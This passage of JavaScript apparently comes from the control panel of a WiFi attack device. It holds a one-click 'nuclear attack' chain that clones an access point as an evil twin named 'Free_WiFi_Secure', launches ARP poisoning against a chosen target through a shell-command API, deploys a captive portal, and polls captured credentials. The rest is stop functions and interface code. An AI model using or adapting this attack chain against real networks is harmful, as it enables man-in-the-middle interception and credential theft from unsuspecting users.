  addAtkLog(`Target identified: ${target}`, 'success');

  // 2. Clone Target AP
  addAtkLog('Step 2: Starting Evil Twin AP...');
  document.getElementById('ap-ssid').value = 'Free_WiFi_Secure';
  await startAP();

  // 3. Start MITM
  addAtkLog(`Step 3: Poisoning ARP for ${target}...`, 'warn');
  await api('terminal_exec', 'POST', { cmd: `/flash/pineapple/arp_poison.sh ${target} 192.168.1.1 br0 &` });

  // 4. Start Captive Portal
  addAtkLog('Step 4: Deploying Captive Portal...');
  await deployCaptive();

  addAtkLog('FULL ATTACK CHAIN ACTIVE.', 'success');
  addLog('One-Click nuclear attack deployed!', 'error');
}

async function stopAllAttacks() {
  addLog('Stopping all offensive operations...', 'warn');
  await stopAP();
  await stopCaptive();
  await api('terminal_exec', 'POST', { cmd: 'killall -9 python3 hostapd tcpdump arp_poison.sh 2>/dev/null' });
  addLog('All attacks halted.', 'info');
  document.getElementById('attack-log').innerHTML = '<div class="log-entry info">All attacks stopped.</div>';
}

// ── WiFi AP Mode selector ──────────────────────────────────────
function setMode(mode) {
  document.querySelectorAll('.toggle-btn[id^=mode]').forEach(b => b.classList.remove('active'));
  document.getElementById(`mode-${mode}`)?.classList.add('active');
}

// ── Auto Refresh ──────────────────────────────────────────────
updateStats();
setInterval(updateStats, 8000);
setInterval(pollCapture, 2000);
setInterval(pollCreds, 5000);

// Tab keyboard shortcuts
document.addEventListener('keydown', e => {
  if (e.target.tagName === 'INPUT' || e.target.tagName === 'TEXTAREA') return;
  const map = {
    '1': 'dashboard', '2': 'wifi', '3': 'clients', '4': 'dns',
    '5': 'captive', '6': 'capture', '7': 'terminal', '8': 'attacks',
    '9': 'settings', '0': 'about'
  };
  if (map[e.key]) document.querySelector(`[data-tab=${map[e.key]}]`)?.click();
});

